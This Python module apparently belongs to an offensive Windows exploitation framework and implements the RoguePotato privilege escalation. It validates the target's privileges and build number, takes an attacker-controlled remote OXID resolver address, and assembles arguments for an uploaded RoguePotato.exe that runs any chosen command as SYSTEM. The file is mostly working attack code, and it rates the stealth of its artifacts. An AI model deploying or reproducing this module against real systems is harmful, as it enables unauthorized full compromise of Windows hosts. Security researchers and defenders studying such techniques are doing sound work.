"""
winxploit.modules.escalation.potato.rogue_potato - RoguePotato
================================================================

Implements the RoguePotato privilege escalation technique which uses
remote DCOM activation and OXID resolver redirection to achieve SYSTEM
token impersonation.

**Mechanism**: RoguePotato starts a fake OXID resolver on a remote
attacker-controlled IP.  When DCOM activation occurs, the OXID resolution
is redirected to the remote resolver, which points back to a local named
pipe on the target.  The resulting NTLM authentication is captured and
impersonated.

This technique bypasses the DCOM hardening introduced in Windows 10 1809
that blocked JuicyPotato, but requires an attacker-controlled remote IP
that the target can reach.

Affected OS: Windows 10 (1809+), Windows 11, Windows Server 2019/2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class RoguePotato(PotatoModuleBase):
    """RoguePotato privilege escalation via remote DCOM OXID resolver
    redirection.

    Bypasses the DCOM hardening that blocks JuicyPotato on Windows 10
    1809+ by redirecting OXID resolution through a remote host.  The
    remote host must run a simple OXID forwarder (``socat`` or the
    bundled redirector) that redirects back to the target's local named
    pipe.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/rogue_potato"
    description = (
        "RoguePotato -- remote DCOM OXID resolver abuse for SYSTEM "
        "escalation on Windows 10 1809+ and Server 2019+"
    )
    authors = ["@decoder_it", "@splinter_code", "Hackchive Labs"]
    references = [
        "https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/",
        "https://github.com/antonioCoco/RoguePotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (RoguePotato executable)",
        "Outbound network connection to remote OXID resolver",
        "Local named pipe creation",
        "DCOM activation",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1809+)",
        "Windows 11",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "rogue_potato"
    variant_binary = "RoguePotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="REMOTE_IP",
            description="Attacker-controlled IP running the OXID resolver redirector",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="REMOTE_PORT",
            description="Port of the remote OXID resolver (default: 135)",
            option_type=OptionType.PORT,
            required=False,
            default=135,
        )
        self.register_option(
            name="PIPE_NAME",
            description="Custom local named pipe name",
            option_type=OptionType.STRING,
            required=False,
            default="RoguePotato",
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Check for SeImpersonatePrivilege and verify OS build >= 1809."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        try:
            stdout, _, _ = await self._exec(
                session, "wmic os get BuildNumber /value"
            )
            if stdout:
                for line in stdout.splitlines():
                    if "BuildNumber=" in line:
                        build = int(line.split("=")[1].strip())
                        if build < 17763:  # < 1809
                            return CheckResult.likely_vulnerable(
                                confidence=0.40,
                                details=(
                                    f"OS build {build} is < 1809; "
                                    f"RoguePotato will work but JuicyPotato "
                                    f"is simpler on this OS."
                                ),
                            )
                        return CheckResult.likely_vulnerable(
                            confidence=0.85,
                            details=(
                                f"OS build {build} is >= 1809; "
                                f"RoguePotato is the appropriate variant "
                                f"(requires remote OXID resolver)."
                            ),
                        )
        except Exception:
            pass

        return base_check

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build RoguePotato command-line arguments."""
        command = self.get_option("COMMAND")
        remote_ip = self.get_option("REMOTE_IP")
        remote_port = self.get_option("REMOTE_PORT")
        pipe_name = self.get_option("PIPE_NAME")
        clsid = self.get_option("CLSID")

        args = [
            f"-r {remote_ip}",
            f'-e "{command}"',
        ]

        if remote_port and remote_port != 135:
            args.append(f"-p {remote_port}")

        if pipe_name:
            args.append(f"-n {pipe_name}")

        if clsid:
            args.append(f"-c {clsid}")

        return " ".join(args)
